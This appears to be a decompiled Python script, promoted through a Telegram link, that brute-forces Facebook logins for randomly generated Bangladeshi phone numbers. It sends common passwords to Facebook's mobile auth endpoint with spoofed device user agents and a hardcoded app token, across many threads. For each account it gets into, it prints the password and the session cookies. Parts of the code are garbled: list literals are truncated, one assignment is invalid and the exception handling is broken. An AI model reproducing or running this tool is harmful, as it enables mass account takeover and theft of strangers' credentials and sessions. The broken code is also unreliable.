# Decode By Error x Ethan

global loop  # inserted
global cps  # inserted
global oks  # inserted
import marshal
import os
import sys
import time
import json
import random
import re
import string
import platform
import base64
import uuid
from bs4 import BeautifulSoup as sop
from bs4 import BeautifulSoup
import requests as ress
from datetime import date
from datetime import datetime
from time import sleep
from os import system as s
from time import sleep as waktu
try:
    import requests
    from concurrent.futures import ThreadPoolExecutor as ThreadPool
    import mechanize
    from requests.exceptions import ConnectionError
except ModuleNotFoundError:
    pass  # postinserted
else:  # inserted
    RED = '[1;91m'
    GREEN = '[1;32m'
    now = datetime.now()
    dt_string = now.strftime('%H:%M')
    current = datetime.now()
    ta = current.year
    bu = current.month
    ha = current.day
    today = date.today()
    loop = 0
    oks = []
    cps = []
    cokbrut = []
    ses = requests.Session()
    uat = []
    ugen = []
    GT-1015: GT-1020 = random.choice(['GT-1015', 'GT-1020', 'GT-1030', 'GT-1035', 'GT-1040', 'GT-1045', 'GT-1050', 'GT-1240', 'GT-1440', 'GT-1450', 'GT-18190', 'GT-18262', 'GT-19060I', 'GT-19082', 'GT-19083', 'GT-19105', 'GT-19152', 'GT-19192', 'GT-19300', 'GT-19505', 'GT-2000', 'GT-20000', 'GT-200s', 'GT-3000', 'GT-414XOP', 'GT-6918', 'GT-7010', 'GT-7020', 'GT-7030', 'GT-7040', 'GT-7050', 'GT-7100', 'GT-7105', 'GT-7110', 'GT-7205', 'GT-7210', 'GT-7240R', 'GT-7245', 'GT-7303', 'GT-7310', 'GT-7320', 'GT-7325', 'GT-7326', 'GT-7340', 'GT-7405', 'GT-7550   5GT-8005', 'GT-8010', 'GT-81', 'GT-810', '
    SM-G532F = random.choice(['GT-I9190', 'KOT49H', 'GT-I9192', 'KOT49H', 'GT-I9300I', 'KTU84P', 'GT-I9300', 'IMM76D', 'GT-I9300', 'JSS15J', 'GT-I9301I', 'KOT4', 'GT-I9301I', 'KOT49H', 'GT-I9500', 'JDQ39', 'GT-I9500', 'LRX22C', 'GT-N5100', 'JZO54K', 'GT-N7100', 'KOT49H', 'GT-N8000', 'JZO54K', 'GT-N8000', 'KOT49H', 'GT-P3110', 'JZO54K', 'GT-P5100', 'IML74K', 'GT-P5100', 'JDQ', 'GT-P5100', 'JDQ39', 'GT-P5100', 'GT-P5110', 'JDQ39', 'GT-P5200', 'KOT49H', 'GT-P5210', 'KOT49H', 'GT-P5220', 'JDQ39', 'GT-S7390', 'JZO54K', 'SAMSUNG', 'SM-A500F', 'SAMSUNG', 'SM-G532F', '
    sim = random.choice(['grameenphone', 'Robi', 'Axiata', 'airtel', 'T-Mobile', 'YOTA'])
    fb = random.choice(['com.facebook.katana', 'com.facebook.orca'])
    fbav = f'{random.randint(111, 999)}.0.0.{random.randint(11, 99)}.{random.randint(111, 999)}'
    fbbv = str(random.randint(111111111, 999999999))
    one = random.choice(['GM1917', 'GM1913', 'GM1911', 'GM1910', 'GM1915'])
    hi = random.choice(['CPH1851', 'CPH1609', 'CPH2385', 'CPH2365', 'CPH2061', 'CPH2373', 'CPH2125', 'CPH1879'])
    samsung = random.choice(['SM-G920F', 'NRD90M', 'SM-T535', 'LRX22G', 'SM-T231', 'KOT49H', 'SM-J320F', 'LMY47V', 'GT-I9190', 'KOT49H', 'GT-N7100', 'KOT49H', 'SM-T561', 'KTU84P', 'GT-N7100', 'KOT49H', 'GT-I9500', 'LRX22C', 'SM-J320F', 'LMY47V', 'SM-G930F', 'NRD90M', 'SM-T561', 'KTU84P', 'SM-T531', 'LRX22G', 'SPH-L720', 'JDQ39', 'SM-G935F', 'NRD90M', 'SM-T561', 'KTU84P', 'SM-T531', 'LMY47V', 'KTU84P', 'SPH-L720', 'JDQ39', 'SM-G935F', 'SM-J320FN', 'LMY47V', 'SM-A500F', 'MMB29M', 'SM-A500FU', 'SM-T311', 'MMB29M', 'SM-A500FU', 'SM-T311', 'GT-P5210', 'SM-T230', '
    lol = random.choice(['SM-J111F', 'WAS-LX1', 'WAS-LX3', 'G3112', 'SM-G885F', 'SM-A520F', 'SM-A260G', 'SM-A810F', 'SM-G388F', 'WAS-LX', 'SM-J720F', 'SM-G532G', 'SM-A6058', 'SM-G8858', 'PRA-LX3', 'PRA-LX2', 'X00ID', 'SM-J701F', 'WAS-L03T', 'SM-j105H'])
    vivo = random.choice(['1718', '1606', '1807', '1730', '1725', '1808', '1714', '2001A', '1719', '2002', '1923A', '1930'])
    code = random.choice(['001', '002', '003', '004', '005', '006', '007', '008', '009', '010', '011', '012', '013', '014', '015', '016', '017', '018', '019', '020'])

    def tanim():
        END = '[FBAN/FB4A;FBAV/' + str(random.randint(111, 999)) + '.0.0.30.91;FBBV/71608355;FBDM/{density=2.90,width=1080,height=2200};FBLC/en_GB;FBRV/844511408;FBCR/zong;FBMF/samsung;FBBD/samsung;FBPN/com.facebook.katana;FBDV/' + str(lol) + ';FBSV/10;FBOP/19;FBCA/armeabi v7a:armeabi;]'
        ua = 'Dalvik/2.1.0 (Linux; U; Android ' + str(random.randrange(5, 14)) + '; ' + str(model) + ' Build/QP1A.' + str(random.randrange(111111, 999999)) + '.' + str(random.randrange(111, 999)) + ') ' + str(END) + ''
        return ua
    logo = '        \n        [1;97m SSS  DDD  N   N      000  333  \n        [1;97mS     D  D NN  N     0  00    3 \n        [1;92m SSS  D  D N N N --- 0 0 0  33  \n        [1;97m    S D  D N  NN     00  0    3 \n        [1;97mSSSS  DDD  N   N      000  333  \n      \n[38;5;77m──────────────────────────────────────────────                 \n[1;97m〘✧〙SC WNER BY  [38;5;222m➤  [1;97m  MD SHAKIRUL ISLAM\n[1;97m〘✧〙FACEBOOK    [38;5;222m➤  [1;97m  MD SHADHIN ISLAM\n[1;97m〘✧〙TOOLS       [38;5;222m➤   [1;97m RANDOM CLONE    [38;5;197m(FREE)\n[38;5;77m──────────────────────────────────────────────'

    def linex():
        print('[38;5;194m──────────────────────────────────────────────')

    def main():
        os.system('clear')
        print(logo)
        print('[1;97m➤  [1] RANDOM CRACK BD')
        print('[1;97m➤  [2] EXIT TOOLS ')
        linex()
        t = input('[1;97m[➤] YOUR CHOICE : ')
        if t in ['1', '01']:
            bhoot()
        if t in ['2', '02']:
            os.system('exit')
        if t in ['E', 'e']:
            os.system('exit')

    def bhoot():
        user = []
        twf = []
        os.getuid
        os.geteuid
        os.system('clear')
        os.system('xdg-open https://t.me/+LRlET_sIrUcxMTk1')
        os.system('xdg-open https://t.me/+LRlET_sIrUcxMTk1')
        print(logo)
        print('[38;5;155m[✧] SIM CODE : 017,016,018,019 ')
        code = input('[1;97m[➤] YOUR CHOICE : ')
        linex()
        os.system('clear')
        print(logo)
        print('[38;5;155m[✧] LIMIT EXAMPLE : 5000,10000,50000 ')
        limit = int(input('[1;97m[➤] YOUR CHOICE : '))
        linex()
        os.system('clear')
        print(logo)
        for nmbr in range(limit):
            nmp = ''.join((random.choice(string.digits) for _ in range(8)))
            user.append(nmp)
        with ThreadPool(max_workers=30) as TANIM:
            tl = str(len(user))
            print('[1;97m[➤] [38;5;222mUSE FLIGHT MOD AFTER 2 MINUTES GET MORE OK IDS <>~~~')
            linex()
            for love in user:
                pwx = [love[2:], love, code + love, code + love[:3], 'bangladesh', 'free fire', 'i love you', 'sadiya', 'mimmim', 'mababa', 'sarmin', 'riya123', 'yousha', 'sabbir', 'mehedi', 'tonmoy', 'ayesha', 'fuckyou', 'tammana', 'nishat']
                ids = code + love
                TANIM.submit(api, ids, pwx, tl)
        print('TOTAL OK [1;92m' + str(len(oks)))

    def api(ids, pwv, tl):
        global loop  # inserted
        sys.stdout.write(f'\r[38;5;155m[➤] SdN_03~FINDING  [38;5;155m[{loop}]  [38;5;155mOK :- {GREEN}{len(oks)} ')
        sys.stdout.flush()
        try:
            for pas in pwv:
                adid = str(uuid.uuid4())
                cutta = {'adid': str(uuid.uuid4()), 'format': 'json', 'device_id': str(uuid.uuid4()), 'email': ids, 'password': pas, 'generate_analytics_claims': '1', 'community_id': '', 'cpl': 'true', 'try_num': '1', 'family_device_id': str(uuid.uuid4()), 'credentials_type': 'password', 'source': 'login', 'error_detail_type': 'button_with_disabled', 'enroll_misauth': 'false', 'generate_session_cookies': '1', 'generate_machine_id': '1', 'currently_logged_in_userid': '0', 'en_GB': 'GB', 'fb_api_req_friendly_name': 'authenticate'}
                bhootxx = {'User-Agent': tanim(), 'Accept-Encoding': 'gzip, deflate', 'Accept': '*/*', 'Connection': 'keep-alive', 'Authorization': 'OAuth 350685531728|62f8ce9f74b12f84c123cc23437a4a32', 'X-FB-Friendly-Name': 'authenticate', 'X-FB-Connection-Bandwidth': str(random.randint(20000, 40000)), 'X-FB-Net-HNI': str(random.randint(20000, 40000)), 'X-FB-SIM-HNI': str(random.randint(20000, 40000)), 'X-FB-Connection-Type': 'unknown', 'Content-Type': 'application/x-www-form-urlencoded', 'X-FB-HTTP-Engine': 'Liger'}
                po = requests.post('https://b-graph.facebook.com/auth/login', data=cutta, headers=bhootxx, allow_redirects=False).json()
                if 'access_token' in po:
                    kuki = po['session_cookies']
                    cok = {}
                    for x in kuki:
                        cok.update({x['name']: x['value']})
                    kuki = ';'.join(['%s=%s' % (key, value) for key, value in cok.items()])
        except Exception as e:
                        ids = re.findall('c_user=(.*);xs', kuki)[0]
                        print('\r[38;5;84m[SHADHIN-LIVE-💚] ' + ids + ' ~~ ' + pas + '[38;5;155m')
                        print('[1;92m[COOKIE] : 💥 : ' + kuki + '[38;5;223m')
                return None
    main()
    os.system('pip install mechanize requests futures bs4==2 > /dev/null')
    os.system('git pull')
    os.system('rm -rf SGBD')
    os.system('pip install bs4')
    os.system('pip install httpx')
    os.system('pip unistall requests')
    os.system('pip install requests')